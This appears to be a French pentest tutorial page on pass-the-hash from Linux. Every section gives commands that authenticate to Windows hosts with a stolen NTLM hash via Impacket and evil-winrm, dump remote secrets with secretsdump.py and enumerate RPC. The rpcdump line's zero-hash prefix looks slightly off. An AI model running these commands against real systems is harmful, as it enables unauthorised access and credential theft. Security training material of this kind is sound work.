---
icon: key
---

# Pass-the-Hash sous Linux

Depuis Linux, nous pouvons faire la même chose avec les outils Impacket.

```bash
smbclient.py whoami.local/administrador@172.16.0.100 -hashes :a87f3a337d73085c45f9416be5787d86

use c$
```

<figure><img src="../../.gitbook/assets/{1A8C52F8-D3A1-4559-A50A-FBE8ED98F5A4}.png" alt=""><figcaption></figcaption></figure>

Pour un accès distant via WinRM, nous pouvons aussi utiliser `evil-winrm`.

```bash
evil-winrm -i 172.16.0.10 -u Administrador -p Password
```

<figure><img src="../../.gitbook/assets/image (3310).png" alt=""><figcaption></figcaption></figure>

La même connexion peut se faire directement avec le hash.

```bash
evil-winrm -i 172.16.0.100 -u Administrador -H a87f3a337d73085c45f9416be5787d86
```

Pour extraire les secrets à distance, nous pouvons utiliser `secretsdump.py`.

```bash
secretsdump.py administrador@172.16.0.100 -hashes :a87f3a337d73085c45f9416be5787d86
```

<figure><img src="../../.gitbook/assets/image (3311).png" alt=""><figcaption></figcaption></figure>

Nous pouvons aussi interroger les services RPC avec `rpcdump.py`.

```bash
rpcdump.py -hashes 000000000000000000000000:a87f3a337d73085c45f9416be5787d86 -port 135 whoami/administrador@172.16.0.100
```

<figure><img src="../../.gitbook/assets/{30E314D3-D03E-49BC-A7CE-2E5C62F6A894}.png" alt=""><figcaption></figcaption></figure>
